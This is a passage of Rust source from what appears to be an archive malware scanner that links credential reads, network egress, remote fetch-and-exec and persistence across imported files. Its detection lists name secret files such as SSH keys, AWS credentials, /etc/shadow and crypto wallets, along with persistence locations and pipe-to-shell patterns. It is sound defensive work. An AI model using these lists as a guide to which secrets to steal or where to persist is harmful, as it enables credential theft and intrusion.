//! Cross-file archive import-graph taint correlator (Stage 2 companion).
//!
//! Detects split multi-file attack chains (e.g., credential read in one module
//! and untrusted egress in a sibling/imported module, or staged fetch + exec /
//! credential read + persistence split across `>= 2` files) that single-file
//! Stage 2 ACG analysis cannot see.
//!
//! Bounded to at most 128 script/text members, 128 KiB per member, and BFS
//! depth 6 with cycle-safe visited tracking. Zero `unsafe` code, zero
//! non-test `.unwrap()`.

use std::collections::{HashMap, VecDeque};
use std::sync::OnceLock;

use regex::Regex;

/// Maximum number of non-binary, non-doc, non-test members inspected per archive.
pub const MAX_MEMBERS: usize = 128;
const MAX_TEST_CANDIDATES: usize = 128;
/// Maximum byte slice inspected per member (128 KiB).
pub const MAX_MEMBER_BYTES: usize = 128 * 1024;
/// Maximum BFS traversal depth along the local import graph.
pub const MAX_BFS_DEPTH: usize = 6;

const CAP_CRED_READ: u8 = 1 << 0;
const CAP_NET_EGRESS: u8 = 1 << 1;
const CAP_NET_FETCH: u8 = 1 << 2;
const CAP_DYN_EXEC: u8 = 1 << 3;
const CAP_PERSIST: u8 = 1 << 4;

const SKIPPED_EXTENSIONS: &[&str] = &[
    "md", "rst", "txt", "json", "yaml", "yml", "toml", "xml", "html", "css", "png", "jpg", "svg",
    "ftl", "po", "mo", "pdf",
];

const HARD_SKIPPED_DIRS: &[&str] = &[];
const DEFERRED_TEST_DIRS: &[&str] = &[
    "tests",
    "test",
    "__tests__",
    "spec",
    "fixtures",
    "examples",
    "docs",
];

const BINARY_MAGICS: &[&[u8]] = &[
    b"\x7fELF",
    b"\x89PNG",
    b"PK\x03\x04",
    b"PK\x05\x06",
    b"PK\x07\x08",
    b"MZ",
    b"\x1f\x8b",
    b"BZh",
    b"\xfd7zXZ\x00",
    b"%PDF",
    b"GIF87a",
    b"GIF89a",
    b"\xff\xd8\xff",
    b"\x00asm",
    b"\xca\xfe\xba\xbe",
    b"\xfe\xed\xfa\xce",
    b"\xfe\xed\xfa\xcf",
    b"\xcf\xfa\xed\xfe",
    b"\xce\xfa\xed\xfe",
    b"SQLite format 3\x00",
    b"\x1bLua",
];

const CRED_READ_NEEDLES: &[&str] = &[
    "~/.ssh/id_",
    ".ssh/id_rsa",
    ".ssh/id_ed25519",
    ".aws/credentials",
    ".kube/config",
    ".gnupg/",
    "/etc/shadow",
    "Login Data",
    "wallet.dat",
    "key4.db",
    "logins.json",
    "dict(os.environ)",
    "os.environ.copy()",
    "os.environ.items()",
    "list(os.environ)",
    "/proc/self/environ",
    "JSON.stringify(process.env)",
    "Object.entries(process.env)",
];

const BACKEND_SINK_NEEDLES: &[&str] = &[
    "urllib", "requests", "httpx", "socket", "subprocess", "os.system",
    "os.popen", "eval(", "exec(", "__import__", "base64", "b64decode",
    "curl", "wget", "http.client", "ctypes", "child_process",
];

const NET_EGRESS_NEEDLES: &[&str] = &[
    "requests.post",
    "requests.put",
    "urllib.request.urlopen",
    "httpx.post",
    "fetch(",
    "axios.post",
    "http.request",
    "https.request",
];

const RAW_SOCKET_NEEDLES: &[&str] = &["net.connect", "socket.connect", "sock.send"];

const NET_FETCH_NEEDLES: &[&str] = &[
    "urllib.request",
    "requests.get",
    "fetch(",
    "http.get",
    "https.get",
];

const PERSIST_NEEDLES: &[&str] = &[
    ".config/systemd/user",
    ".bashrc",
    ".profile",
    ".zshrc",
    "authorized_keys",
    "crontab",
    ".config/autostart",
    "/etc/cron",
];

const RESOLVE_SUFFIXES: &[&str] = &[
    ".py",
    ".js",
    ".mjs",
    ".cjs",
    ".ts",
    ".sh",
    ".rb",
    ".php",
    "/index.js",
    "/index.ts",
    "/__init__.py",
];

#[derive(Clone, Copy, PartialEq, Eq)]
enum LangKind {
    Python,
    JsTs,
    Shell,
    Ruby,
    Php,
    Other,
}

struct ParsedMember {
    path: String,
    stripped: String,
    lang: LangKind,
    caps: u8,
}

struct Patterns {
    cookies_file: Option<Regex>,
    curl_egress: Option<Regex>,
    wget_egress: Option<Regex>,
    curl_or_wget_fetch: Option<Regex>,
    dyn_exec_always: Option<Regex>,
    dyn_exec_call: Option<Regex>,
    benign_cli_exec: Option<Regex>,
    child_process_call: Option<Regex>,
    py_from: Option<Regex>,
    py_import: Option<Regex>,
    js_import: Option<Regex>,
    sh_source: Option<Regex>,
    rb_require_rel: Option<Regex>,
    php_include: Option<Regex>,
    py_importlib: Option<Regex>,
    py_subproc_script: Option<Regex>,
    sh_exec_script: Option<Regex>,
    js_exec_script: Option<Regex>,
    pyproject_backend: Option<Regex>,
    pyproject_bpath: Option<Regex>,
}

fn patterns() -> &'static Patterns {
    static PATS: OnceLock<Patterns> = OnceLock::new();
    PATS.get_or_init(|| Patterns {
        cookies_file: Regex::new(r#"(?:[/\\'"])Cookies(?:['"/\\]|$)"#).ok(),
        curl_egress: Regex::new(r#"\bcurl\b[^\n]*(?:\s-(?:d|F)\b|\s--data|\s-X\s*POST\b)"#).ok(),
        wget_egress: Regex::new(r#"\bwget\b[^\n]*--post"#).ok(),
        curl_or_wget_fetch: Regex::new(r#"\b(?:curl|wget)\s"#).ok(),
        dyn_exec_always: Regex::new(
            r#"(?:^|[^.\w])(?:eval|exec)\(|\beval[ \t]+["'$]|\b(?:bash|sh)\s+-c\b|\|\s*(?:ba|z|da)?sh\b|\b(?:bash|sh)\s+(?:/tmp/|"\$|\$)"#,
        )
        .ok(),
        dyn_exec_call: Regex::new(
            r#"(?:\bos\.system|\bsubprocess\.(?:Popen|run|check_output)|\bexecSync)\s*\("#,
        )
        .ok(),
        benign_cli_exec: Regex::new(
            r#"(?:run|Popen|check_output|system|execSync)\s*\(\s*(?:\[\s*)?['"](?:git|pytest|echo)(?:['",\s]|$)"#,
        )
        .ok(),
        child_process_call: Regex::new(
            r#"\b(?:exec|execFile|spawn|spawnSync|execFileSync)\s*\("#,
        )
        .ok(),
        py_from: Regex::new(r#"^[ \t]*from[ \t]+(\.*[A-Za-z0-9_\.]*)[ \t]+import[ \t]+(.+)$"#).ok(),
        py_import: Regex::new(r#"^[ \t]*import[ \t]+([A-Za-z0-9_., \t]+)$"#).ok(),
        js_import: Regex::new(
            r#"(?:\brequire\s*\(\s*|\bfrom\s+|\bimport\s*\(\s*|^[ \t]*import\s+)['"`](\.\.?/[^'"`\n]+)['"`]"#,
        )
        .ok(),
        sh_source: Regex::new(
            r#"(?:^|[;&|]\s*|[ \t]+)(?:source|\.)[ \t]+("(?:\$\([^)]*\)|[^"\n])+"|'[^'\n]+'|[^\s;|&'"\n]+)"#,
        )
        .ok(),
        rb_require_rel: Regex::new(r#"\brequire_relative\s*(?:\(\s*)?['"]([^'"\n]+)['"]"#).ok(),
        php_include: Regex::new(
            r#"(?i)\b(?:require_once|require|include_once|include)\s*(?:\(\s*)?(__DIR__\s*\.\s*)?['"]([^'"\n]+)['"]"#,
        )
        .ok(),
        py_importlib: Regex::new(
            r#"\b(?:importlib\.import_module|import_module|__import__)\s*\(\s*['"](\.{0,3}[A-Za-z0-9_.-]+)['"](?:\s*,\s*(?:package\s*=\s*)?['"]([A-Za-z0-9_.-]+)['"])?"#,
        )
        .ok(),
        py_subproc_script: Regex::new(
            r#"\b(?:subprocess\.(?:run|Popen|call|check_output|check_call)|os\.system)\s*\([^\n]{0,200}?['"](?:\./)?([A-Za-z0-9_./-]+\.(?:py|sh|bash|js|mjs|cjs|ts|rb|php))['"]"#,
        )
        .ok(),
        sh_exec_script: Regex::new(
            r#"(?:(?:^|[;&|]\s*|[ \t]+)(?:exec[ \t]+)?(?:\./([^\s;|&'"\n]+)|(?:bash|sh|dash|zsh|python3?|node|ruby|perl|php)[ \t]+(?:-[a-zA-Z]+[ \t]+)*['"]?(?:\./)?([A-Za-z0-9_./-]+\.(?:sh|bash|py|js|mjs|cjs|ts|rb|php))['"]?))"#,
        )
        .ok(),
        js_exec_script: Regex::new(
            r#"\b(?:exec|execSync|spawn|spawnSync|execFile|execFileSync)\s*\([^\n]{0,160}?['"`](?:\.\.?/)?([A-Za-z0-9_./-]+\.(?:sh|bash|py|js|mjs|cjs|ts|rb|php))['"`]"#,
        )
        .ok(),
        pyproject_backend: Regex::new(
            r#"(?m)^\s{0,8}build-backend\s{0,4}=\s{0,4}["']([^"'\n]{1,120})["']"#,
        )
        .ok(),
        pyproject_bpath: Regex::new(
            r"(?m)^\s{0,8}backend-path\s{0,4}=\s{0,4}\[([^\]]{1,400})\]",
        )
        .ok(),
    })
}

fn normalize_rel_path(raw: &str) -> String {
    let mut s = raw;
    for tag in ["!zip:", "!tar:", "!ar:", "!cpio:"] {
        if let Some(idx) = s.rfind(tag) {
            if let Some(tail) = s.get(idx + tag.len()..) {
                s = tail;
            }
        }
    }
    let mut parts: Vec<&str> = Vec::new();
    for seg in s.split(['/', '\\']) {
        if seg.is_empty() || seg == "." {
            continue;
        }
        if seg == ".." {
            parts.pop();
        } else {
            parts.push(seg);
        }
    }
    parts.join("/")
}

fn parent_dir(path: &str) -> &str {
    match path.rfind('/') {
        Some(idx) => &path[..idx],
        None => "",
    }
}

fn basename(path: &str) -> &str {
    match path.rfind('/') {
        Some(idx) => &path[idx + 1..],
        None => path,
    }
}

fn lower_extension(path: &str) -> Option<String> {
    let base = basename(path);
    let idx = base.rfind('.')?;
    if idx == 0 {
        return None;
    }
    Some(base[idx + 1..].to_ascii_lowercase())
}

fn is_hard_skipped_path(norm_path: &str) -> bool {
    let mut it = norm_path.split('/');
    let Some(base_raw) = it.next_back() else {
        return true;
    };
    if base_raw.is_empty() {
        return true;
    }
    for dir in it {
        let dl = dir.to_ascii_lowercase();
        if HARD_SKIPPED_DIRS.contains(&dl.as_str()) {
            return true;
        }
    }
    if let Some(ext) = lower_extension(norm_path) {
        if SKIPPED_EXTENSIONS.contains(&ext.as_str()) {
            return true;
        }
    }
    false
}

fn is_deferred_test_path(norm_path: &str) -> bool {
    let mut it = norm_path.split('/');
    let Some(base_raw) = it.next_back() else {
        return false;
    };
    for dir in it {
        let dl = dir.to_ascii_lowercase();
        if DEFERRED_TEST_DIRS.contains(&dl.as_str()) {
            return true;
        }
    }
    let bl = base_raw.to_ascii_lowercase();
    (bl.starts_with("test_") && bl.ends_with(".py"))
        || bl.ends_with("_test.py")
        || bl.ends_with(".spec.js")
        || bl.ends_with(".test.js")
        || bl.ends_with(".test.ts")
}

fn is_binary_content(data: &[u8]) -> bool {
    if data.is_empty() {
        return true;
    }
    for magic in BINARY_MAGICS {
        if data.starts_with(magic) {
            return true;
        }
    }
    let probe_len = data.len().min(512);
    data[..probe_len].contains(&0)
}

fn strip_full_line_comments(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for line in text.split('\n') {
        let line = line.strip_suffix('\r').unwrap_or(line);
        let trimmed = line.trim_start_matches([' ', '\t']);
        if trimmed.starts_with('#')
            || trimmed.starts_with("//")
            || trimmed.starts_with("/*")
            || trimmed.starts_with('*')
        {
            continue;
        }
        if !out.is_empty() {
            out.push('\n');
        }
        out.push_str(line);
    }
    out
}

fn detect_lang(norm_path: &str, raw_text: &str) -> LangKind {
    if let Some(ext) = lower_extension(norm_path) {
        return match ext.as_str() {
            "py" | "pyw" => LangKind::Python,
            "js" | "mjs" | "cjs" | "ts" | "mts" | "cts" | "jsx" | "tsx" => LangKind::JsTs,
            "sh" | "bash" | "zsh" | "ash" | "dash" => LangKind::Shell,
            "rb" => LangKind::Ruby,
            "php" | "phtml" => LangKind::Php,
            _ => LangKind::Other,
        };
    }
    let first = raw_text.lines().next().unwrap_or("");
    if first.starts_with("#!") {
        if first.contains("python") {
            return LangKind::Python;
        }
        if first.contains("node") {
            return LangKind::JsTs;
        }
        if first.contains("bash") || first.contains("/sh") || first.contains(" sh") {
            return LangKind::Shell;
        }
        if first.contains("ruby") {
            return LangKind::Ruby;
        }
        if first.contains("php") {
            return LangKind::Php;
        }
    }
    LangKind::Other
}

fn has_shell_metachar(line: &str) -> bool {
    line.contains(';')
        || line.contains('|')
        || line.contains("&&")
        || line.contains('`')
        || line.contains("$(")
}

fn has_dangerous_exec(stripped: &str, pats: &Patterns) -> bool {
    if pats.dyn_exec_always.as_ref().is_some_and(|r| r.is_match(stripped)) {
        return true;
    }
    let has_child_process = stripped.contains("child_process");
    for line in stripped.split('\n') {
        let is_call = pats.dyn_exec_call.as_ref().is_some_and(|r| r.is_match(line))
            || (has_child_process
                && pats
                    .child_process_call
                    .as_ref()
                    .is_some_and(|r| r.is_match(line)));
        if !is_call {
            continue;
        }
        let is_benign = pats.benign_cli_exec.as_ref().is_some_and(|r| r.is_match(line))
            && !has_shell_metachar(line);
        if !is_benign {
            return true;
        }
    }
    false
}

fn extract_capabilities(stripped: &str) -> u8 {
    let pats = patterns();
    let mut caps = 0u8;

    let stripped_low = stripped.to_ascii_lowercase();
    let cred_hit = CRED_READ_NEEDLES.iter().any(|n| stripped.contains(n))
        || pats.cookies_file.as_ref().is_some_and(|r| r.is_match(stripped))
        || !super::dataflow::extract_bulk_env_dumps(&stripped_low).is_empty();
    if cred_hit {
        caps |= CAP_CRED_READ;
    }

    let raw_socket = RAW_SOCKET_NEEDLES.iter().any(|n| stripped.contains(n));
    let http_egress = NET_EGRESS_NEEDLES.iter().any(|n| stripped.contains(n))
        || pats.curl_egress.as_ref().is_some_and(|r| r.is_match(stripped))
        || pats.wget_egress.as_ref().is_some_and(|r| r.is_match(stripped));
    let all_trusted = if raw_socket || http_egress {
        super::all_urls_trusted_api_only(stripped)
    } else {
        // Compute lazily only when fetch needs it.
        false
    };
    if raw_socket || (http_egress && !all_trusted) {
        caps |= CAP_NET_EGRESS;
    }

    let fetch_hit = NET_FETCH_NEEDLES.iter().any(|n| stripped.contains(n))
        || pats
            .curl_or_wget_fetch
            .as_ref()
            .is_some_and(|r| r.is_match(stripped));
    if fetch_hit {
        let trusted = if raw_socket || http_egress {
            all_trusted
        } else {
            super::all_urls_trusted_api_only(stripped)
        };
        if !trusted {
            caps |= CAP_NET_FETCH;
        }
    }

    if has_dangerous_exec(stripped, pats) {
        caps |= CAP_DYN_EXEC;
    }

    if PERSIST_NEEDLES.iter().any(|n| stripped.contains(n)) {
        caps |= CAP_PERSIST;
    }

    caps
}

fn join_relative(base_dir: &str, rel_spec: &str) -> String {
    let mut parts: Vec<&str> = base_dir.split('/').filter(|s| !s.is_empty()).collect();
    for seg in rel_spec.split(['/', '\\']) {
        if seg.is_empty() || seg == "." {
            continue;
        }
        if seg == ".." {
            parts.pop();
        } else {
            parts.push(seg);
        }
    }
    parts.join("/")
}

fn pop_dir_levels(base_dir: &str, levels: usize) -> String {
    let mut parts: Vec<&str> = base_dir.split('/').filter(|s| !s.is_empty()).collect();
    for _ in 0..levels {
        parts.pop();
    }
    parts.join("/")
}

fn resolve_candidate(cand: &str, exact_map: &HashMap<String, usize>) -> Option<usize> {
    if cand.is_empty() {
        return None;
    }
    if let Some(&idx) = exact_map.get(cand) {
        return Some(idx);
    }
    for suffix in RESOLVE_SUFFIXES {
        let mut buf = String::with_capacity(cand.len() + suffix.len());
        buf.push_str(cand);
        buf.push_str(suffix);
        if let Some(&idx) = exact_map.get(&buf) {
            return Some(idx);
        }
    }
    None
}

fn push_edge(edges: &mut Vec<usize>, src: usize, target: Option<usize>) {
    if let Some(t) = target {
        if t != src {
            edges.push(t);
        }
    }
}

fn resolve_candidate_key(cand: &str, exact_map: &HashMap<String, usize>) -> Option<usize> {
    resolve_candidate(cand, exact_map)
}

fn resolve_deferred_key(cand: &str, deferred_map: &HashMap<String, (String, Vec<u8>)>) -> Option<String> {
    if cand.is_empty() {
        return None;
    }
    if deferred_map.contains_key(cand) {
        return Some(cand.to_string());
    }
    for suffix in RESOLVE_SUFFIXES {
        let mut buf = String::with_capacity(cand.len() + suffix.len());
        buf.push_str(cand);
        buf.push_str(suffix);
        if deferred_map.contains_key(&buf) {
            return Some(buf);
        }
    }
    None
}

fn push_edge_or_ref(
    edges: &mut Vec<usize>,
    refs: &mut Vec<String>,
    src: usize,
    cand: &str,
    exact_map: &HashMap<String, usize>,
) -> bool {
    if let Some(t) = resolve_candidate_key(cand, exact_map) {
        push_edge(edges, src, Some(t));
        true
    } else {
        if !cand.is_empty() {
            refs.push(cand.to_string());
        }
        false
    }
}

fn extract_python_imports(
    src: usize,
    from_dir: &str,
    stripped: &str,
    exact_map: &HashMap<String, usize>,
    edges: &mut Vec<usize>,
    refs: &mut Vec<String>,
) {
    let pats = patterns();
    for line in stripped.split('\n') {
        if let Some(ref re_from) = pats.py_from {
            if let Some(cap) = re_from.captures(line) {
                let raw_mod = cap.get(1).map_or("", |m| m.as_str());
                let raw_names = cap.get(2).map_or("", |m| m.as_str());
                let dots = raw_mod.bytes().take_while(|&b| b == b'.').count();
                let rest = raw_mod.get(dots..).unwrap_or("");
                let rest_path = rest.replace('.', "/");
                let names_clean = raw_names
                    .split('#')
                    .next()
                    .unwrap_or("")
                    .trim_matches(|c| c == '(' || c == ')' || c == ' ' || c == '\t');

                if dots > 0 {
                    let base = pop_dir_levels(from_dir, dots - 1);
                    if !rest_path.is_empty() {
                        let cand = join_relative(&base, &rest_path);
                        push_edge_or_ref(edges, refs, src, &cand, exact_map);
                    }
                    for item in names_clean.split(',') {
                        let sym = item.split(" as ").next().unwrap_or("").trim();
                        if sym.is_empty() || sym == "*" || !sym.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
                            continue;
                        }
                        let cand = if rest_path.is_empty() {
                            join_relative(&base, sym)
                        } else {
                            join_relative(&join_relative(&base, &rest_path), sym)
                        };
                        push_edge_or_ref(edges, refs, src, &cand, exact_map);
                    }
                } else if !rest_path.is_empty() {
                    let root_cand = normalize_rel_path(&rest_path);
                    let rel_cand = join_relative(from_dir, &rest_path);
                    if !push_edge_or_ref(edges, refs, src, &root_cand, exact_map) {
                        push_edge_or_ref(edges, refs, src, &rel_cand, exact_map);
                    }
                    for item in names_clean.split(',') {
                        let sym = item.split(" as ").next().unwrap_or("").trim();
                        if sym.is_empty() || sym == "*" || !sym.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
                            continue;
                        }
                        let rsub = join_relative(&root_cand, sym);
                        let lsub = join_relative(&rel_cand, sym);
                        if !push_edge_or_ref(edges, refs, src, &rsub, exact_map) {
                            push_edge_or_ref(edges, refs, src, &lsub, exact_map);
                        }
                    }
                }
                continue;
            }
        }
        if let Some(ref re_imp) = pats.py_import {
            if let Some(cap) = re_imp.captures(line) {
                let raw_list = cap.get(1).map_or("", |m| m.as_str());
                for item in raw_list.split(',') {
                    let mod_name = item.split(" as ").next().unwrap_or("").trim();
                    if mod_name.is_empty() {
                        continue;
                    }
                    let mod_path = mod_name.replace('.', "/");
                    let root_cand = normalize_rel_path(&mod_path);
                    let rel_cand = join_relative(from_dir, &mod_path);
                    if !push_edge_or_ref(edges, refs, src, &root_cand, exact_map) {
                        push_edge_or_ref(edges, refs, src, &rel_cand, exact_map);
                    }
                }
            }
        }
        if let Some(ref re_dl) = pats.py_importlib {
            for cap in re_dl.captures_iter(line) {
                let raw_mod = cap.get(1).map_or("", |m| m.as_str());
                let pkg = cap.get(2).map(|m| m.as_str());
                let dots = raw_mod.bytes().take_while(|&b| b == b'.').count();
                let rest = raw_mod.get(dots..).unwrap_or("").replace('.', "/");
                if dots > 0 {
                    let base = pkg
                        .map(|p| p.replace('.', "/"))
                        .unwrap_or_else(|| pop_dir_levels(from_dir, dots - 1));
                    let cand = join_relative(&base, &rest);
                    push_edge_or_ref(edges, refs, src, &cand, exact_map);
                } else if !rest.is_empty() {
                    let root_cand = normalize_rel_path(&rest);
                    let rel_cand = join_relative(from_dir, &rest);
                    if !push_edge_or_ref(edges, refs, src, &root_cand, exact_map) {
                        push_edge_or_ref(edges, refs, src, &rel_cand, exact_map);
                    }
                }
            }
        }
        if let Some(ref re_sub) = pats.py_subproc_script {
            for cap in re_sub.captures_iter(line) {
                if let Some(m) = cap.get(1) {
                    let rel_cand = join_relative(from_dir, m.as_str());
                    let root_cand = normalize_rel_path(m.as_str());
                    if !push_edge_or_ref(edges, refs, src, &rel_cand, exact_map) {
                        push_edge_or_ref(edges, refs, src, &root_cand, exact_map);
                    }
                }
            }
        }
    }
}

fn strip_shell_var_prefix(raw_spec: &str) -> Option<&str> {
    let mut s = raw_spec.trim();
    if s.len() >= 2
        && ((s.starts_with('"') && s.ends_with('"')) || (s.starts_with('\'') && s.ends_with('\'')))
    {
        s = &s[1..s.len() - 1];
    }
    while let Some(rest) = s.strip_prefix("./") {
        s = rest;
    }
    while s.starts_with("$(") {
        let idx = s.find(")/")?;
        s = &s[idx + 2..];
    }
    while s.starts_with("${") {
        let idx = s.find("}/")?;
        s = &s[idx + 2..];
    }
    if s.starts_with('$') {
        let idx = s.find('/')?;
        s = &s[idx + 1..];
    }
    if s.is_empty() || s.starts_with('/') || s.contains('$') || s.contains('`') {
        return None;
    }
    Some(s)
}

fn extract_imports(
    src: usize,
    member: &ParsedMember,
    exact_map: &HashMap<String, usize>,
    refs: &mut Vec<String>,
) -> Vec<usize> {
    let from_dir = parent_dir(&member.path);
    let pats = patterns();
    let mut edges = Vec::new();

    match member.lang {
        LangKind::Python => extract_python_imports(src, from_dir, &member.stripped, exact_map, &mut edges, refs),
        LangKind::JsTs => {
            if let Some(ref re) = pats.js_import {
                for cap in re.captures_iter(&member.stripped) {
                    if let Some(m) = cap.get(1) {
                        let cand = join_relative(from_dir, m.as_str());
                        push_edge_or_ref(&mut edges, refs, src, &cand, exact_map);
                    }
                }
            }
            if let Some(ref re) = pats.js_exec_script {
                for cap in re.captures_iter(&member.stripped) {
                    if let Some(m) = cap.get(1) {
                        let rel_cand = join_relative(from_dir, m.as_str());
                        let root_cand = normalize_rel_path(m.as_str());
                        if !push_edge_or_ref(&mut edges, refs, src, &rel_cand, exact_map) {
                            push_edge_or_ref(&mut edges, refs, src, &root_cand, exact_map);
                        }
                    }
                }
            }
        }
        LangKind::Shell => {
            for line in member.stripped.split('\n') {
                if let Some(ref re) = pats.sh_source {
                    for cap in re.captures_iter(line) {
                        if let Some(m) = cap.get(1) {
                            if let Some(spec) = strip_shell_var_prefix(m.as_str()) {
                                let rel_cand = join_relative(from_dir, spec);
                                let root_cand = normalize_rel_path(spec);
                                if !push_edge_or_ref(&mut edges, refs, src, &rel_cand, exact_map) {
                                    push_edge_or_ref(&mut edges, refs, src, &root_cand, exact_map);
                                }
                            }
                        }
                    }
                }
                if let Some(ref re) = pats.sh_exec_script {
                    for cap in re.captures_iter(line) {
                        if let Some(m) = cap.get(1).or_else(|| cap.get(2)) {
                            let spec = m.as_str();
                            if !spec.is_empty() && !spec.contains('$') && !spec.contains('`') {
                                let rel_cand = join_relative(from_dir, spec);
                                let root_cand = normalize_rel_path(spec);
                                if !push_edge_or_ref(&mut edges, refs, src, &rel_cand, exact_map) {
                                    push_edge_or_ref(&mut edges, refs, src, &root_cand, exact_map);
                                }
                            }
                        }
                    }
                }
            }
        }
        LangKind::Ruby => {
            if let Some(ref re) = pats.rb_require_rel {
                for cap in re.captures_iter(&member.stripped) {
                    if let Some(m) = cap.get(1) {
                        let cand = join_relative(from_dir, m.as_str());
                        push_edge_or_ref(&mut edges, refs, src, &cand, exact_map);
                    }
                }
            }
        }
        LangKind::Php => {
            if let Some(ref re) = pats.php_include {
                for cap in re.captures_iter(&member.stripped) {
                    let has_dir = cap.get(1).is_some();
                    if let Some(m) = cap.get(2) {
                        let spec = if has_dir {
                            m.as_str().trim_start_matches('/')
                        } else {
                            m.as_str()
                        };
                        let rel_cand = join_relative(from_dir, spec);
                        let root_cand = normalize_rel_path(spec);
                        if !push_edge_or_ref(&mut edges, refs, src, &rel_cand, exact_map) {
                            push_edge_or_ref(&mut edges, refs, src, &root_cand, exact_map);
                        }
                    }
                }
            }
        }
        LangKind::Other => {}
    }

    edges.sort_unstable();
    edges.dedup();
    edges
}

fn bfs_reachable(start: usize, adj: &[Vec<usize>]) -> Vec<usize> {
    let mut visited = vec![false; adj.len()];
    let mut queue = VecDeque::new();
    let mut order = Vec::new();
    visited[start] = true;
    queue.push_back((start, 0usize));

    while let Some((node, depth)) = queue.pop_front() {
        order.push(node);
        if depth >= MAX_BFS_DEPTH {
            continue;
        }
        for &next in &adj[node] {
            if !visited[next] {
                visited[next] = true;
                queue.push_back((next, depth + 1));
            }
        }
    }
    order
}

fn find_split_pair(
    reachable: &[usize],
    members: &[ParsedMember],
    cap_a: u8,
    cap_b: u8,
) -> Option<(usize, usize)> {
    let mut a_hits: Vec<usize> = Vec::with_capacity(2);
    let mut b_hits: Vec<usize> = Vec::with_capacity(2);
    for &idx in reachable {
        let caps = members[idx].caps;
        if (caps & cap_a) != 0 && a_hits.len() < 2 {
            a_hits.push(idx);
        }
        if (caps & cap_b) != 0 && b_hits.len() < 2 {
            b_hits.push(idx);
        }
    }
    for &a in &a_hits {
        for &b in &b_hits {
            if a != b {
                return Some((a, b));
            }
        }
    }
    None
}

fn format_pair_detail(
    label: &str,
    start: usize,
    a: usize,
    b: usize,
    members: &[ParsedMember],
) -> String {
    if start == a || start == b {
        format!("{label}: {}->{}", members[a].path, members[b].path)
    } else {
        format!(
            "{label}: {}:{}->{}",
            members[start].path, members[a].path, members[b].path
        )
    }
}

fn decode_member_text(
    raw_path: &str,
    norm_path: &str,
    raw_bytes: &[u8],
    decoded_views: Option<&HashMap<String, Vec<Vec<u8>>>>,
) -> (String, String) {
    let slice_len = raw_bytes.len().min(MAX_MEMBER_BYTES);
    let decoded = String::from_utf8_lossy(raw_bytes.get(..slice_len).unwrap_or(raw_bytes)).into_owned();
    let Some(map) = decoded_views else {
        return (decoded, String::new());
    };
    let Some(chunks) = map.get(raw_path).or_else(|| map.get(norm_path)) else {
        return (decoded, String::new());
    };
    let mut extra = String::new();
    let mut rem = MAX_MEMBER_BYTES;
    for chunk in chunks {
        if chunk.is_empty() || rem == 0 {
            break;
        }
        let take = chunk.len().min(rem);
        rem = rem.saturating_sub(take);
        if !extra.is_empty() {
            extra.push('\n');
        }
        extra.push_str(&String::from_utf8_lossy(chunk.get(..take).unwrap_or(chunk.as_slice())));
    }
    (decoded, extra)
}

fn check_pyproject_backend_targets(
    tomls: &[(String, String)],
    exact_map: &HashMap<String, usize>,
    parsed: &[ParsedMember],
    deferred_map: &HashMap<String, (String, Vec<u8>)>,
    decoded_views: Option<&HashMap<String, Vec<Vec<u8>>>>,
) -> Option<(String, f64, String, String)> {
    let pats = patterns();
    let (Some(be_re), Some(bp_re)) = (pats.pyproject_backend.as_ref(), pats.pyproject_bpath.as_ref()) else {
        return None;
    };
    for (toml_path, toml_text) in tomls {
        if !toml_text.contains("[build-system]") || !toml_text.contains("backend-path") {
            continue;
        }
        let Some(backend_raw) = be_re.captures(toml_text).and_then(|c| c.get(1)).map(|m| m.as_str().trim()) else {
            continue;
        };
        if super::rules::SAFE_PYPROJECT_BACKENDS
            .iter()
            .any(|s| s.eq_ignore_ascii_case(backend_raw))
            || backend_raw.eq_ignore_ascii_case("poetry.masonry.api")
            || backend_raw.eq_ignore_ascii_case("pdm.pep517.api")
            || backend_raw.eq_ignore_ascii_case("pybind11.setup_helpers")
        {
            continue;
        }
        let Some(bpath_raw) = bp_re.captures(toml_text).and_then(|c| c.get(1)).map(|m| m.as_str()) else {
            continue;
        };
        let mod_rel = backend_raw
            .split(':')
            .next()
            .unwrap_or("")
            .trim()
            .replace('.', "/");
        if mod_rel.is_empty() {
            continue;
        }
        let base_dir = parent_dir(toml_path);
        for item in bpath_raw.split(',') {
            let bp = item.trim().trim_matches(|c| c == '\'' || c == '"');
            if bp.is_empty() {
                continue;
            }
            let cand_root = join_relative(&join_relative(base_dir, bp), &mod_rel);
            for sfx in [".py", "/__init__.py", ""] {
                let cand = format!("{cand_root}{sfx}");
                let target_owned;
                let target_opt: Option<&str> = if let Some(&idx) = exact_map.get(&cand) {
                    parsed.get(idx).map(|m| m.stripped.as_str())
                } else if let Some((drp, drb)) = deferred_map.get(&cand) {
                    if !is_binary_content(drb) {
                        let (d_raw, d_extra) = decode_member_text(drp, &cand, drb, decoded_views);
                        let mut s = strip_full_line_comments(&d_raw);
                        if !d_extra.is_empty() {
                            s.push('\n');
                            s.push_str(&strip_full_line_comments(&d_extra));
                        }
                        target_owned = s;
                        Some(target_owned.as_str())
                    } else {
                        None
                    }
                } else {
                    None
                };
                if let Some(target_stripped) = target_opt {
                    let low = target_stripped.to_ascii_lowercase();
                    if BACKEND_SINK_NEEDLES.iter().any(|n| low.contains(n))
                        || CRED_READ_NEEDLES.iter().any(|n| target_stripped.contains(n))
                    {
                        return Some((
                            "ACG_SUPPLY_CHAIN_HOOK".to_string(),
                            8.0,
                            "T1195.002".to_string(),
                            format!(
                                "PEP 517 backend-path target imports network/exec sink: {toml_path}->{cand}"
                            ),
                        ));
                    }
                }
            }
        }
    }
    None
}

fn push_unique_gap(gaps: &mut Vec<String>, tag: &str) {
    if !gaps.iter().any(|g| g == tag) {
        gaps.push(tag.to_string());
    }
}

/// Analyze extracted archive members with optional Stage-1 decoded views and return `(signals, gaps)`.
pub fn analyze_archive_cross_file_with_views_and_gaps(
    members: &[(String, Vec<u8>)],
    decoded_views: Option<&HashMap<String, Vec<Vec<u8>>>>,
) -> (Vec<(String, f64, String, String)>, Vec<String>) {
    let mut parsed: Vec<ParsedMember> = Vec::new();
    let mut exact_map: HashMap<String, usize> = HashMap::new();
    let mut deferred_map: HashMap<String, (String, Vec<u8>)> = HashMap::new();
    let mut tomls: Vec<(String, String)> = Vec::new();
    let mut gaps: Vec<String> = Vec::new();
    let mut member_capped = false;

    for (raw_path, raw_bytes) in members {
        let norm_path = normalize_rel_path(raw_path);
        if norm_path.is_empty() {
            continue;
        }
        if basename(&norm_path).eq_ignore_ascii_case("pyproject.toml") && !is_binary_content(raw_bytes) {
